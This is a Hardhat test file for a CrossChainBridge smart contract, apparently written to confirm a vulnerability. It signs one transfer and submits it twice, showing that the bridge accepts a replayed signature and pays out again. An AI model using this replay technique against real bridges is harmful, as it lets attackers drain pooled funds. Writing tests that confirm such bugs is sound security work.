import { expect } from "chai";
import pkg from "hardhat";
const { ethers } = pkg;

describe("CrossChainBridge Replay Attack", function () {
  let bridge;
  let token;
  let owner;
  let validator;
  let recipient;

  beforeEach(async function () {
    [owner, validator, recipient] = await ethers.getSigners();

    // Deploy Mock Token
    const Token = await ethers.getContractFactory("GovernanceToken");
    token = await Token.deploy();
    await token.waitForDeployment();

    // Deploy Bridge
    const Bridge = await ethers.getContractFactory("CrossChainBridge");
    bridge = await Bridge.deploy(await token.getAddress(), validator.address);
    await bridge.waitForDeployment();

    // Fund Bridge
    await token.transfer(await bridge.getAddress(), ethers.parseEther("1000"));
  });

  async function getSignature(recipient, amount, nonce, signer) {
    const hash = ethers.solidityPackedKeccak256(
      ["address", "uint256", "uint256"],
      [recipient, amount, nonce]
    );
    return await signer.signMessage(ethers.getBytes(hash));
  }

  it("should allow a replay attack (Vulnerability Confirmation)", async function () {
    const amount = ethers.parseEther("10");
    const nonce = 0;
    
    const signature = await getSignature(recipient.address, amount, nonce, validator);

    // First process: Success
    await bridge.processTransfer(recipient.address, amount, nonce, signature);
    expect(await token.balanceOf(recipient.address)).to.equal(amount);

    // Second process with SAME signature: Should fail but CURRENTLY succeeds due to BUG
    await bridge.processTransfer(recipient.address, amount, nonce, signature);
    console.log("REPLAY ATTACK SUCCESSFUL (Bug confirmed)");
  });
});
